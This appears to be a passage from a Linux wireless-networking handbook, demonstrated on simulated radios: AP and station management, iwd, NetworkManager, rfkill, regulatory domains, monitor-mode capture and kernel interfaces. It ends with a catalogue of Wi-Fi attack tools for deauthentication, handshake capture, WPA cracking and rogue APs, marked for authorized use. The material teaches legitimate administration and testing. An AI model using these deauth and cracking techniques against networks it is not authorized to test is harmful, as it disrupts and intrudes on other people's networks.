ht_caps_info=000c
$ hostapd_cli -i wlan0 get_config
bssid=02:00:00:00:00:00
ssid=lab-ap
wps_state=disabled
wpa=2
key_mgmt=WPA-PSK
group_cipher=CCMP
rsn_pairwise_cipher=CCMP
$ hostapd_cli -i wlan0 interface
Available interfaces:
wlan0

### the associated stations
$ hostapd_cli -i wlan0 all_sta
02:00:00:00:01:00
flags=[AUTH][ASSOC][AUTHORIZED][SHORT_PREAMBLE][WMM][HT]
aid=1
capability=0x430
listen_interval=5
supported_rates=02 04 0b 16 0c 12 18 24 30 48 60 6c
timeout_next=NULLFUNC POLL
dot11RSNAStatsSTAAddress=02:00:00:00:01:00
dot11RSNAStatsVersion=1
dot11RSNAStatsSelectedPairwiseCipher=00-0f-ac-4
dot11RSNAStatsTKIPLocalMICFailures=0
dot11RSNAStatsTKIPRemoteMICFailures=0
wpa=2
AKMSuiteSelector=00-0f-ac-2
hostapdWPAPTKState=11
hostapdWPAPTKGroupState=0
rx_packets=7
tx_packets=5
rx_bytes=594
tx_bytes=524
inactive_msec=197
signal=-30
rx_rate_info=130 mcs 8
tx_rate_info=10
ht_mcs_bitmask=ffff0000000000000000
connected_time=0
supp_op_classes=5151525354737475767778797a7b7c7d7e7f808182
ht_caps_info=0x13fe
ext_capab=04004a0201404040000120
$ hostapd_cli -i wlan0 list_sta
02:00:00:00:01:00

### deauthenticate the station (it will try to reassociate afterwards)
$ hostapd_cli -i wlan0 deauthenticate 02:00:00:00:01:00
OK
$ hostapd_cli -i wlan0 all_sta | head -2
02:00:00:00:01:00
flags=[SHORT_PREAMBLE][WMM][HT]

### channel switch announcement (CSA) to channel 11 (2462 MHz)
$ hostapd_cli -i wlan0 chan_switch 5 2462
OK
$ hostapd_cli -i wlan0 status | grep -E "^channel|^freq"
freq=2462
channel=11
```

The CSA and `deauthenticate` are genuine 802.11 actions carried over the hwsim
medium: the station really leaves and the channel really changes.

## 15.5 `iwd` and `iwctl`

**Purpose.** `iwd` (iNet wireless daemon, Intel) is the lean alternative to
`wpa_supplicant`: a single small daemon with **no hand-written config files**, a
first-class **D-Bus API**, its own network store, and a built-in DHCP client, so
a station comes fully up on its own. **Interface:** nl80211 to the kernel;
D-Bus (`net.connman.iwd`) to clients. **Package:** `iwd` everywhere. **Status:**
current (3.x). **vs `wpa_supplicant`:** smaller and simpler for stations, uses
the kernel's crypto, stores networks as `/var/lib/iwd/<ssid>.<type>`; but
`hostapd`/`wpa_supplicant` still own AP mode and the widest EAP matrix.

`iwctl` is the interactive/scriptable client.

### iwctl commands

| Group | Commands |
|---|---|
| Adapters/devices | `adapter list`, `device list`, `device <d> set-property Powered on` |
| Scan/connect | `station <d> scan`, `station <d> get-networks`, `station <d> connect <ssid>`, `station <d> disconnect` |
| State | `station <d> show`, `known-networks list`, `known-networks <ssid> forget` |
| AP / ad-hoc | `ap <d> start <ssid> <psk>`, `ad-hoc <d> start …` |
| EAP | networks provisioned with a `.8021x` file in `/var/lib/iwd/` |

A PSK network is provisioned by a tiny `/var/lib/iwd/<ssid>.psk` file
(`[Security] Passphrase=…`) — exactly what `iwctl --passphrase … connect` writes.

### In the lab

`iwd` managing one station while a hostapd AP (moved into its own network
namespace so iwd ignores it) provides the network:

<!-- include-code: shell ../examples/tools/40-iwd.sh -->

```text
### AP + DHCP in their own netns
[wifi_ap_netns: wpa2 AP 'lab-iwd' ch 6 in netns apns; DHCP 10.42.0.1/24]

### pre-provision the PSK (what 'iwctl --passphrase ... connect' writes)
$ cat /var/lib/iwd/lab-iwd.psk
[Security]
Passphrase=labpass123

### start iwd (root netns: it sees only wlan1)
[wifi_sta_iwd: iwd started (pid 171)]

### iwctl: device and adapter lists
$ iwctl device list
                                    Devices
--------------------------------------------------------------------------------
  Name                  Address               Powered     Adapter     Mode
--------------------------------------------------------------------------------
  wlan1                 02:00:00:00:01:00     on          phy1        station

$ iwctl adapter list
                                    Adapters
--------------------------------------------------------------------------------
  Name      Powered   Vendor                Model
--------------------------------------------------------------------------------
  phy1      on        -                     -


### iwd auto-scans on power-up; after it settles, list the networks
$ iwctl station wlan1 get-networks
                               Available networks
--------------------------------------------------------------------------------
      Network name                      Security            Signal
--------------------------------------------------------------------------------
  >   lab-iwd                           psk                 ****


### connect, then show the station and known networks
$ iwctl station wlan1 connect lab-iwd
$ iwctl station wlan1 show
                                 Station: wlan1
--------------------------------------------------------------------------------
  Settable  Property              Value
--------------------------------------------------------------------------------
            Scanning              no
            State                 connected
            Connected network     lab-iwd
            IPv4 address          10.42.0.98
            ConnectedBss          02:00:00:00:00:00
            Frequency             2437
            Channel               6
            Security              WPA2-Personal
            RSSI                  -30 dBm
            AverageRSSI           -30 dBm
            RxMode                802.11n
            RxMCS                 8
            TxMode                802.11n
            TxMCS                 4
            TxBitrate             39000 Kbit/s
            RxBitrate             13000 Kbit/s
            ExpectedThroughput    9937 Kbit/s

$ iwctl known-networks list
                                 Known Networks
--------------------------------------------------------------------------------
  Name                              Security     Hidden     Last connected
--------------------------------------------------------------------------------
  lab-iwd                           psk                     Dec  9,  6:29 PM

$ ip -brief addr show wlan1
wlan1            UP             10.42.0.98/24 fe80::ff:fe00:100/64

### iwd exposes the same state over D-Bus
$ busctl --system tree net.connman.iwd | sed -n "1,12p"
└─ /net
  └─ /net/connman
    └─ /net/connman/iwd
      ├─ /net/connman/iwd/1
      │ └─ /net/connman/iwd/1/5
      │   └─ /net/connman/iwd/1/5/6c61622d697764_psk
      │     └─ /net/connman/iwd/1/5/6c61622d697764_psk/020000000000
      └─ /net/connman/iwd/6c61622d697764_psk
```

## 15.6 NetworkManager and `nmcli`

**Purpose.** NetworkManager is the desktop/server connection manager: it drives
a supplicant (`wpa_supplicant` by default, or `iwd`), runs DHCP/DNS, stores
connection *profiles*, and handles Wi-Fi, Ethernet, VPN and mobile in one place.
**Interface:** nl80211 indirectly (through its supplicant backend); its own
**D-Bus API** (`org.freedesktop.NetworkManager`) to clients. **Package:**
`network-manager` (Debian/Ubuntu), `NetworkManager` (Fedora/Arch). **Status:**
current (1.50+). `nmcli` is the CLI, `nmtui` the ncurses TUI.

### nmcli commands

| Object | Commands |
|---|---|
| `general` | `nmcli general status`, `nmcli general hostname` |
| `radio` | `nmcli radio`, `nmcli radio wifi on/off` |
| `device` | `nmcli device status`, `device wifi list`, `device wifi rescan`, `device wifi connect <ssid> password <p>`, `device wifi hotspot`, `device set <if> managed no` |
| `connection` | `connection show`, `connection add/modify/up/down/delete` |

A profile's security lives in the `802-11-wireless-security` setting:
`key-mgmt` is `wpa-psk` (WPA2), `sae` (WPA3), `owe`, or `wpa-eap` (Enterprise);
`psk=` holds the passphrase. MAC randomization is
`wifi.cloned-mac-address=random`.

### In the lab

NetworkManager (wpa_supplicant backend) scanning, connecting to a WPA2 AP, and
creating a WPA3-SAE profile:

<!-- include-code: shell ../examples/tools/50-nmcli.sh -->

```text
### AP + DHCP in their own netns
[wifi_ap_netns: wpa2 AP 'lab-nm' ch 6 in netns apns; DHCP 10.42.0.1/24]

### start NetworkManager (wpa_supplicant backend)
[wifi_nm: NetworkManager started (pid 164)]

### nmcli: general, radio and device status
$ nmcli --version
nmcli tool, version 1.52.1
$ nmcli general status
STATE         CONNECTIVITY  WIFI-HW  WIFI     WWAN-HW  WWAN     METERED
disconnected  none          enabled  enabled  missing  enabled  unknown
$ nmcli radio
WIFI-HW  WIFI     WWAN-HW  WWAN
enabled  enabled  missing  enabled
$ nmcli device status
DEVICE         TYPE      STATE                   CONNECTION
lo             loopback  connected (externally)  lo
wlan1          wifi      disconnected            --
p2p-dev-wlan1  wifi-p2p  disconnected            --
hwsim0         unknown   unmanaged               --

### scan and list access points (retry until the AP is seen)
$ nmcli -f SSID,MODE,CHAN,SIGNAL,SECURITY device wifi list
SSID    MODE   CHAN  SIGNAL  SECURITY
lab-nm  Infra  6     100     WPA2

### connect to the WPA2 AP (gets a DHCP lease from the netns dnsmasq)
$ nmcli device wifi connect lab-nm password labpass123

Device 'wlan1' successfully activated with '90977d30-220f-45b1-b648-d785b586f281'.
$ nmcli -f GENERAL.STATE,GENERAL.CONNECTION,IP4.ADDRESS device show wlan1
GENERAL.STATE:                          100 (connected)
GENERAL.CONNECTION:                     lab-nm
IP4.ADDRESS[1]:                         10.42.0.98/24
$ nmcli connection show
NAME    UUID                                  TYPE      DEVICE
lab-nm  90977d30-220f-45b1-b648-d785b586f281  wifi      wlan1
lo      50539653-c69d-44f0-9b91-60aae310326f  loopback  lo

### the 802-11-wireless-security settings of the new profile
$ nmcli -f 802-11-wireless.ssid,802-11-wireless-security.key-mgmt connection show lab-nm
802-11-wireless.ssid:                   lab-nm
802-11-wireless-security.key-mgmt:      wpa-psk

### a SAE (WPA3) profile can be created without connecting
$ nmcli connection add type wifi ifname wlan1 con-name wpa3-demo ssid lab-wpa3
Connection 'wpa3-demo' (977a94fe-d597-44fa-99b5-3289de8d9e86) successfully added.
$ nmcli connection modify wpa3-demo wifi-sec.key-mgmt sae wifi-sec.psk labpass123
$ nmcli -f 802-11-wireless-security.key-mgmt connection show wpa3-demo
802-11-wireless-security.key-mgmt:      sae
```

## 15.7 `rfkill`

**Purpose.** List and toggle the **soft** (software) and **hard** (physical
switch) radio blocks the kernel tracks for every wireless device. **Interface:**
`/dev/rfkill` (a character device) plus `/sys/class/rfkill/`. **Package:**
`rfkill` (Debian/Ubuntu/Arch; part of `util-linux` on Fedora). **Status:**
current. A soft-blocked radio refuses all operations until unblocked, so
`rfkill list` is the first thing to check when an interface "does nothing".

| Command | Effect |
|---|---|
| `rfkill list [wifi]` | show every block (or just Wi-Fi) |
| `rfkill block wifi` / `unblock wifi` | soft-block / unblock by type |
| `rfkill block <id>` | block one device by index |

### In the lab

```text
### rfkill: list, block, unblock
$ rfkill list
0: phy0: Wireless LAN
	Soft blocked: no
	Hard blocked: no
1: phy1: Wireless LAN
	Soft blocked: no
	Hard blocked: no
$ rfkill --version
rfkill from util-linux 2.41.5
$ rfkill block wlan
$ rfkill list wifi
0: phy0: Wireless LAN
	Soft blocked: yes
	Hard blocked: no
1: phy1: Wireless LAN
	Soft blocked: yes
	Hard blocked: no
$ ls -l /dev/rfkill
crw-rw-r-- 1 root root 10, 242 Dec  9 18:04 /dev/rfkill
$ rfkill unblock wlan
$ rfkill list wifi
0: phy0: Wireless LAN
	Soft blocked: no
	Hard blocked: no
1: phy1: Wireless LAN
	Soft blocked: no
	Hard blocked: no
```

A hard block (`Hard blocked: yes`) can only be cleared with the physical
switch/BIOS and is *not reproducible in the lab* — hwsim exposes the soft block
only.

## 15.8 Regulatory: `iw reg`, the kernel regdb, `crda`

**Purpose.** Every radio must obey the channels, bandwidths, TX-power limits and
DFS rules of its operating country. **Interface:** nl80211 (`iw reg`), and the
kernel loading a signed database. **Status:** since Linux 4.15 the regulatory
database lives **inside the kernel's firmware path** — `/lib/firmware/regulatory.db`
(plus `.p7s` signature), shipped by the **`wireless-regdb`** package and loaded
directly by the kernel. The old **`crda`** user-space agent (and `regdbdump`) is
**obsolete and no longer packaged** in current distributions.

| Command | Effect |
|---|---|
| `iw reg get` | show the current domain (global + per-phy if self-managed) |
| `iw reg set <CC>` | request a country (ISO 3166-1 alpha-2), e.g. `US`, `DE`, `JP` |
| `cat /sys/module/cfg80211/parameters/ieee80211_regdom` | the boot-time hint |

The actual hint can come from the user (`iw reg set`), the AP's country IE
(802.11d), the driver, or `CONFIG_CFG80211_DEFAULT_REGDOM`. DFS channels (5 GHz
weather-radar bands) are flagged `NO-IR`/`DFS` in the domain and require a CAC
listen period before an AP may beacon — real DFS/radar is *not reproducible in
the lab*, but the per-channel flags are.

### In the lab

```text
### the regulatory domain (hwsim starts in the world domain '00')
$ iw reg get
global
country 00: DFS-UNSET
	(755 - 928 @ 2), (N/A, 20), (N/A), PASSIVE-SCAN
	(2402 - 2472 @ 40), (N/A, 20), (N/A)
	(2457 - 2482 @ 20), (N/A, 20), (N/A), AUTO-BW, PASSIVE-SCAN
	(2474 - 2494 @ 20), (N/A, 20), (N/A), NO-OFDM, PASSIVE-SCAN
	(5170 - 5250 @ 80), (N/A, 20), (N/A), AUTO-BW, PASSIVE-SCAN
	(5250 - 5330 @ 80), (N/A, 20), (0 ms), DFS, AUTO-BW, PASSIVE-SCAN
	(5490 - 5730 @ 160), (N/A, 20), (0 ms), DFS, PASSIVE-SCAN
	(5735 - 5835 @ 80), (N/A, 20), (N/A), PASSIVE-SCAN
	(57240 - 63720 @ 2160), (N/A, 0), (N/A)

--- set a country, re-read: the kernel applies the regdb rules ---
$ iw reg set US
$ iw reg get | sed -n "1,14p"
global
country US: DFS-FCC
	(902 - 904 @ 2), (N/A, 30), (N/A)
	(904 - 920 @ 16), (N/A, 30), (N/A)
	(920 - 928 @ 8), (N/A, 30), (N/A)
	(2400 - 2472 @ 40), (N/A, 30), (N/A)
	(5150 - 5250 @ 80), (N/A, 23), (N/A), AUTO-BW
	(5250 - 5350 @ 80), (N/A, 24), (0 ms), DFS, AUTO-BW
	(5470 - 5730 @ 160), (N/A, 24), (0 ms), DFS
	(5730 - 5850 @ 80), (N/A, 30), (N/A), AUTO-BW
	(5850 - 5895 @ 40), (N/A, 27), (N/A), NO-OUTDOOR, AUTO-BW, PASSIVE-SCAN
	(5925 - 7125 @ 320), (N/A, 12), (N/A), NO-OUTDOOR, PASSIVE-SCAN
	(57240 - 71000 @ 2160), (N/A, 40), (N/A)

$ iw reg set DE
$ iw reg get | sed -n "1,12p"
global
country DE: DFS-ETSI
	(2400 - 2483 @ 40), (N/A, 20), (N/A)
	(5150 - 5250 @ 80), (N/A, 23), (N/A), NO-OUTDOOR, AUTO-BW
	(5250 - 5350 @ 80), (N/A, 20), (0 ms), NO-OUTDOOR, DFS, AUTO-BW
	(5470 - 5725 @ 160), (N/A, 26), (0 ms), DFS
	(5725 - 5875 @ 80), (N/A, 13), (N/A)
	(5945 - 6425 @ 320), (N/A, 23), (N/A), NO-OUTDOOR
	(57000 - 66000 @ 2160), (N/A, 40), (N/A)


### the signed database that the kernel loads
$ ls -l /lib/firmware/regulatory.db*
lrwxrwxrwx 1 root root   22 Dec  9 18:02 /lib/firmware/regulatory.db -> regulatory.db-upstream
-rw-r--r-- 1 root root 6348 Nov  5 22:38 /lib/firmware/regulatory.db-debian
-rw-r--r-- 1 root root 6348 Nov  5 22:38 /lib/firmware/regulatory.db-upstream
lrwxrwxrwx 1 root root   26 Dec  9 18:02 /lib/firmware/regulatory.db.p7s -> regulatory.db.p7s-upstream
-rw-r--r-- 1 root root 1118 Nov  5 22:38 /lib/firmware/regulatory.db.p7s-debian
-rw-r--r-- 1 root root 1085 Nov  5 22:38 /lib/firmware/regulatory.db.p7s-upstream
$ dpkg-query -W -f "\${Package} \${Version}\n" wireless-regdb
wireless-regdb 2026.09.03-1~deb13u1
$ dmesg | grep -i "regulatory\|cfg80211" | tail -6
[    1.845136] cfg80211: Loading compiled-in X.509 certificates for regulatory database

### per-channel 5 GHz limits the regdb imposes (after US)
$ iw reg set US
$ iw phy phy0 info | sed -n "/5180.0 MHz/,/5260.0 MHz/p" | head -16
			* 5180.0 MHz [36] (23.0 dBm)
			* 5200.0 MHz [40] (23.0 dBm)
			* 5220.0 MHz [44] (23.0 dBm)
			* 5240.0 MHz [48] (23.0 dBm)
			* 5260.0 MHz [52] (24.0 dBm) (radar detection)
```

## 15.9 Legacy Wireless Extensions (`iwconfig`, `iwlist`, `iwspy`, `iwpriv`)

**Purpose / status.** The pre-nl80211 toolset, from the **`wireless-tools`**
package. **Deprecated**: WEXT cannot express WPA/WPA2/WPA3, HT/VHT/HE/EHT, mesh,
P2P or most of what a modern radio does, and the kernel's WEXT layer is a
thin compatibility shim over cfg80211. They survive only to read old scripts and
for the 2.x→2026 translation. Use `iw` (and `ip`) instead.

| Legacy (WEXT) | Modern (nl80211) |
|---|---|
| `iwconfig wlan0` | `iw dev wlan0 link` / `iw dev wlan0 info` |
| `iwconfig wlan0 essid X key Y` | a supplicant (`iw` only does open/WEP) |
| `iwconfig wlan0 channel 6` | `iw dev wlan0 set channel 6` |
| `iwlist wlan0 scan` | `iw dev wlan0 scan` |
| `iwlist wlan0 channel` | `iw phy phy0 channels` / `iw dev wlan0 info` |
| `iwlist wlan0 rate` | `iw dev wlan0 station dump` (negotiated) |
| `ifconfig wlan0 up` | `ip link set wlan0 up` |
| `iwspy`, `iwpriv` | no replacement (driver-private; effectively dead) |

### In the lab

<!-- include-code: shell ../examples/tools/70-legacy-wext.sh -->

```text
### iwconfig: the WEXT view of the interfaces
$ iwconfig
lo        no wireless extensions.

hwsim0    no wireless extensions.

wlan0     IEEE 802.11  ESSID:off/any
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:off

wlan1     IEEE 802.11  ESSID:off/any
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:off

$ iwconfig wlan0
wlan0     IEEE 802.11  ESSID:off/any
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:off


### legacy -> modern equivalents
# iwconfig wlan0            ->  iw dev wlan0 link / iw dev wlan0 info
$ iw dev wlan0 info
Interface wlan0
	ifindex 2
	wdev 0x1
	addr 02:00:00:00:00:00
	type managed
	wiphy 0
	txpower 20.00 dBm
	multicast TXQ:
		qsz-byt	qsz-pkt	flows	drops	marks	overlmt	hashcol	tx-bytes	tx-packets
		0	0	0	0	0	0	0	0		0

# iwlist wlan0 scan        ->  iw dev wlan0 scan
$ iwlist wlan1 scanning
wlan1     Scan completed :
          Cell 01 - Address: 02:00:00:00:00:00
                    Channel:6
                    Frequency:2.437 GHz (Channel 6)
                    Quality=70/70  Signal level=-30 dBm
                    Encryption key:on
                    ESSID:"lab-legacy"
                    Bit Rates:1 Mb/s; 2 Mb/s; 5.5 Mb/s; 11 Mb/s; 6 Mb/s
                              9 Mb/s; 12 Mb/s; 18 Mb/s
                    Bit Rates:24 Mb/s; 36 Mb/s; 48 Mb/s; 54 Mb/s
                    Mode:Master
                    Extra:tsf=000000000027eaff
                    Extra: Last beacon: 39ms ago
                    IE: Unknown: 000A6C61622D6C6567616379
                    IE: Unknown: 010882848B960C121824
                    IE: Unknown: 030106
                    IE: Unknown: 2A0104
                    IE: Unknown: 32043048606C
                    IE: IEEE 802.11i/WPA2 Version 1
                        Group Cipher : CCMP
                        Pairwise Ciphers (1) : CCMP
                        Authentication Suites (1) : PSK
                    IE: Unknown: 3B025100
                    IE: Unknown: 2D1A0C001BFFFF000000000000000000000100000000000000000000
                    IE: Unknown: 3D1606000000000000000000000000000000000000000000
                    IE: Unknown: 7F080400400200000040
                    IE: Unknown: DD180050F2020101010003A4000027A4000042435E0062322F00


# iwlist wlan0 channel     ->  iw dev wlan0 info ; iw phy phy0 channels
$ iwlist wlan1 channel | sed -n "1,8p"
wlan1     32 channels in total; available frequencies :
          Channel 01 : 2.412 GHz
          Channel 02 : 2.417 GHz
          Channel 03 : 2.422 GHz
          Channel 04 : 2.427 GHz
          Channel 05 : 2.432 GHz
          Channel 06 : 2.437 GHz
          Channel 07 : 2.442 GHz

# iwlist wlan0 frequency/rate/txpower
$ iwlist wlan1 frequency | sed -n "1,6p"
wlan1     32 channels in total; available frequencies :
          Channel 01 : 2.412 GHz
          Channel 02 : 2.417 GHz
          Channel 03 : 2.422 GHz
          Channel 04 : 2.427 GHz
          Channel 05 : 2.432 GHz

### iwspy and iwpriv are effectively dead on nl80211 drivers
$ iwspy wlan0
wlan0     Interface doesn't support wireless statistic collection

[exit status 255]
$ iwpriv wlan0
wlan0     no private ioctls.


### set channel: WEXT 'iwconfig channel' vs modern 'iw set channel'
# changing type/channel needs the interface down first
$ ip link set wlan1 down
$ iw dev wlan1 set type monitor
$ ip link set wlan1 up
$ iw dev wlan1 set channel 1
$ iwconfig wlan1
wlan1     IEEE 802.11  Mode:Monitor  Frequency:2.412 GHz  Tx-Power=20 dBm
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Power Management:off

$ ip link set wlan1 down
$ iw dev wlan1 set type managed
$ ip link set wlan1 up
```

## 15.10 Capture and monitor tools

Full treatment is in Chapter 17 (monitor mode, radiotap, injection) and the
capture chapter; this is the catalogue entry. **Monitor mode** (`iw ... set type
monitor`, or a dedicated monitor vif) hands every received 802.11 frame, with a
**radiotap** header, to `libpcap`, so the same `tcpdump`/`tshark`/Wireshark you
use for Ethernet decode Wi-Fi.

| Tool | Use | Package |
|---|---|---|
| `iw … interface add mon0 type monitor` | create a monitor vif (modern, no airmon-ng) | `iw` |
| `airmon-ng` | one-shot monitor setup + kill interfering processes | `aircrack-ng` |
| `tcpdump -i mon0 -e type mgt subtype beacon` | live capture with 802.11/radiotap filters | `tcpdump` |
| `tshark -i mon0 -Y wlan.fc.type_subtype==0x08` | capture + deep decode (`wlan.*`/`radiotap.*`/`eapol`) | `tshark` |
| `ethtool -i wlan0`, `readlink /sys/class/net/wlan0/device/driver` | identify driver/chipset | `ethtool` |

### In the lab

A monitor vif capturing real beacons that hostapd emits over the hwsim medium,
decoded by both `tcpdump` and `tshark`:

<!-- include-code: shell ../examples/tools/80-monitor-capture.sh -->

```text
### identify the radio/driver (ethtool, sysfs)
$ ethtool -i wlan0
driver: mac80211_hwsim
version: 7.3.8
firmware-version: N/A
expansion-rom-version:
bus-info: hwsim0
supports-statistics: yes
supports-test: no
supports-eeprom-access: no
supports-register-dump: no
supports-priv-flags: no
$ readlink -f /sys/class/net/wlan0/device/driver
/sys/bus/platform/drivers/mac80211_hwsim
$ iw dev wlan0 info | grep -E "wiphy|type|addr"
	addr 02:00:00:00:00:00
	type managed
	wiphy 0

### start a hostapd AP on wlan0 (channel 6) as a frame source
[wifi_ap: open AP 'lab-mon' on wlan0, channel 6]

### a dedicated monitor vif on phy1, tuned to channel 6
$ iw phy phy1 interface add mon0 type monitor
$ ip link set mon0 up
$ iw dev mon0 set channel 6
$ iw dev mon0 info
Interface mon0
	ifindex 5
	wdev 0x100000002
	addr 02:00:00:00:01:00
	type monitor
	wiphy 1
	channel 6 (2437 MHz), width: 20 MHz (no HT), center1: 2437 MHz
	txpower 20.00 dBm

### tcpdump: beacons with radiotap on the monitor interface
$ timeout 4 tcpdump -i mon0 -c 5 -ne type mgt subtype beacon 2>/dev/null
18:04:52.694301 2355252us tsft 1.0 Mb/s 2437 MHz 11b -30dBm signal antenna 0 BSSID:02:00:00:00:00:00 DA:ff:ff:ff:ff:ff:ff SA:02:00:00:00:00:00 Beacon (lab-mon) [1.0* 2.0* 5.5* 11.0* 6.0 9.0 12.0 18.0 Mbit] ESS CH: 6
18:04:52.796756 2457695us tsft 1.0 Mb/s 2437 MHz 11b -30dBm signal antenna 0 BSSID:02:00:00:00:00:00 DA:ff:ff:ff:ff:ff:ff SA:02:00:00:00:00:00 Beacon (lab-mon) [1.0* 2.0* 5.5* 11.0* 6.0 9.0 12.0 18.0 Mbit] ESS CH: 6
18:04:52.899138 2560078us tsft 1.0 Mb/s 2437 MHz 11b -30dBm signal antenna 0 BSSID:02:00:00:00:00:00 DA:ff:ff:ff:ff:ff:ff SA:02:00:00:00:00:00 Beacon (lab-mon) [1.0* 2.0* 5.5* 11.0* 6.0 9.0 12.0 18.0 Mbit] ESS CH: 6
18:04:53.001529 2662475us tsft 1.0 Mb/s 2437 MHz 11b -30dBm signal antenna 0 BSSID:02:00:00:00:00:00 DA:ff:ff:ff:ff:ff:ff SA:02:00:00:00:00:00 Beacon (lab-mon) [1.0* 2.0* 5.5* 11.0* 6.0 9.0 12.0 18.0 Mbit] ESS CH: 6
18:04:53.103957 2764890us tsft 1.0 Mb/s 2437 MHz 11b -30dBm signal antenna 0 BSSID:02:00:00:00:00:00 DA:ff:ff:ff:ff:ff:ff SA:02:00:00:00:00:00 Beacon (lab-mon) [1.0* 2.0* 5.5* 11.0* 6.0 9.0 12.0 18.0 Mbit] ESS CH: 6

### tshark: decode the same frames (type/subtype, SSID, radiotap)
$ timeout 6 tshark -i mon0 -c 3 -Y wlan.fc.type_subtype==0x08 \
  -T fields -e wlan.sa -e wlan.ssid -e radiotap.channel.freq 2>/dev/null
02:00:00:00:00:00	6c61622d6d6f6e	2437
02:00:00:00:00:00	6c61622d6d6f6e	2437
02:00:00:00:00:00	6c61622d6d6f6e	2437

### airmon-ng view of the same stack
$ airmon-ng

PHY	Interface	Driver		Chipset

phy1	mon0		??????		non-mac80211 device? (report this!)
phy0	wlan0		??????		non-mac80211 device? (report this!)
```

On `mac80211_hwsim` the radiotap **channel/flags fields are real** (the frames
truly carry them) but the **signal/noise and PHY-rate fields are synthetic** —
treat them as placeholders, not measurements.

## 15.11 Underneath the tools: nl80211 by hand, sysfs, debugfs, ethtool

Every `iw` command is a **generic-netlink** message to the `nl80211` family;
programs reach it with `libnl` (the C example in Chapter 21) or language
bindings (Go `mdlayher/wifi`, the Rust `nl80211` crate). The kernel also exports
read-only state as files: **sysfs** (`/sys/class/ieee80211/<phy>/`,
`/sys/class/net/<if>/`) for stable per-device attributes, and **debugfs**
(`/sys/kernel/debug/ieee80211/<phy>/`) for mac80211's internal counters, station
tables and hardware flags (see the config chapter). `ethtool -i` reports the
driver and firmware behind an interface.

### In the lab

<!-- include-code: shell ../examples/tools/15-nl80211-sysfs.sh -->

```text
### nl80211 is a generic-netlink family; iw resolves it by name
$ iw --version
iw version 6.9
$ genl-ctrl-list 2>/dev/null | grep -i nl80211 || echo "(genl-ctrl-list not installed; nl80211 id is resolved by iw via CTRL_CMD_GETFAMILY)"
(genl-ctrl-list not installed; nl80211 id is resolved by iw via CTRL_CMD_GETFAMILY)
# 'iw dev' == NL80211_CMD_GET_INTERFACE dump; add --debug to see the raw msg
$ iw dev wlan0 info
Interface wlan0
	ifindex 2
	wdev 0x1
	addr 02:00:00:00:00:00
	type managed
	wiphy 0
	txpower 20.00 dBm
	multicast TXQ:
		qsz-byt	qsz-pkt	flows	drops	marks	overlmt	hashcol	tx-bytes	tx-packets
		0	0	0	0	0	0	0	0		0

### sysfs: the cfg80211/mac80211 object tree
$ ls /sys/class/ieee80211/
phy0
phy1
$ cat /sys/class/ieee80211/phy0/index
0
$ cat /sys/class/ieee80211/phy0/macaddress
02:00:00:00:00:00
$ ls /sys/class/net/wlan0/
addr_assign_type
addr_len
address
broadcast
carrier
carrier_changes
carrier_down_count
carrier_up_count
dev_id
dev_port
device
dormant
duplex
flags
gro_flush_timeout
ifalias
ifindex
iflink
link_mode
mtu
name_assign_type
napi_defer_hard_irqs
netdev_group
operstate
phy80211
power
proto_down
queues
speed
statistics
subsystem
testing
threaded
tx_queue_len
type
uevent
wireless
$ cat /sys/class/net/wlan0/address
02:00:00:00:00:00
$ cat /sys/class/net/wlan0/type
1

### debugfs: mac80211/cfg80211 internal state
$ ls /sys/kernel/debug/ieee80211/phy0/ 2>/dev/null | head
airtime_flags
aql_enable
aql_pending
aql_threshold
aql_txq_limit
aqm
force_tx_status
fragmentation_threshold
ht40allow_map
hw_conf
$ cat /sys/kernel/debug/ieee80211/phy0/hwflags 2>/dev/null | head
HOST_BROADCAST_PS_BUFFERING
SIGNAL_DBM
AMPDU_AGGREGATION
SUPPORTS_PS
PS_NULLFUNC_STACK
MFP_CAPABLE
WANT_MONITOR_VIF
SUPPORT_FAST_XMIT
REPORTS_TX_ACK_STATUS
QUEUE_CONTROL
$ ls /sys/kernel/debug/ieee80211/phy0/netdev:wlan0/ 2>/dev/null | head
active_links
aid
ap_power_level
aqm
beacon_loss
beacon_timeout
bssid
dormant_links
flags
hw_queues

### module view
$ lsmod | grep -E "mac80211|cfg80211|hwsim"
mac80211_hwsim        151552  0
mac80211             1687552  1 mac80211_hwsim
libarc4                12288  1 mac80211
cfg80211             1515520  2 mac80211_hwsim,mac80211
$ modinfo mac80211_hwsim | grep -E "^filename|^description|^parm:" | head
filename:       /lib/modules/7.3.8/kernel/drivers/net/wireless/virtual/mac80211_hwsim.ko
description:    Software simulator of 802.11 radio(s) for mac80211
parm:           radios:Number of simulated radios (int)
parm:           channels:Number of concurrent channels (int)
parm:           paged_rx:Use paged SKBs for RX instead of linear ones (bool)
parm:           rctbl:Handle rate control table (bool)
parm:           support_p2p_device:Support P2P-Device interface type (bool)
parm:           mlo:Support MLO (bool)
parm:           multi_radio:Support Multiple Radios per wiphy (bool)
parm:           regtest:The type of regulatory test we want to run (int)
```

## 15.12 Security and WIDS tooling (authorized use only)

The attack/detection landscape is Chapters 18–19; this is the catalogue, with
each tool's identity and version confirmed in the lab. **These are for networks
you own or are explicitly authorized to assess.** On `mac80211_hwsim` the shared
medium does carry injected frames, so the tools *run*, but there is no real RF
and nothing here is aimed at a real network.

| Tool(s) | Role | Package | Refcard |
|---|---|---|---|
| `airmon-ng`, `airodump-ng`, `aireplay-ng`, `aircrack-ng`, `airbase-ng` | monitor capture, injection/deauth, handshake capture, offline WEP/WPA crack, rogue AP | `aircrack-ng` | B.10 |
| `hcxdumptool`, `hcxpcapngtool` (`hcxtools`) | capture PMKID/handshakes, convert to hashcat `22000` | `hcxdumptool`, `hcxtools` | B.11 |
| `mdk4` | beacon/deauth/auth flood generator to test your own WIDS | `mdk4` | B.13 |
| `reaver`, `bully`, `wash` | WPS PIN attacks / WPS AP discovery | `reaver`, `bully` | B.12 |
| `bettercap` | scriptable recon/attack framework (`wifi.recon`, `wifi.deauth`) | `bettercap` | B.14 |
| `macchanger` | change/randomize a MAC address | `macchanger` | — |
| `nmap` | host/service discovery once on-network | `nmap` | — |
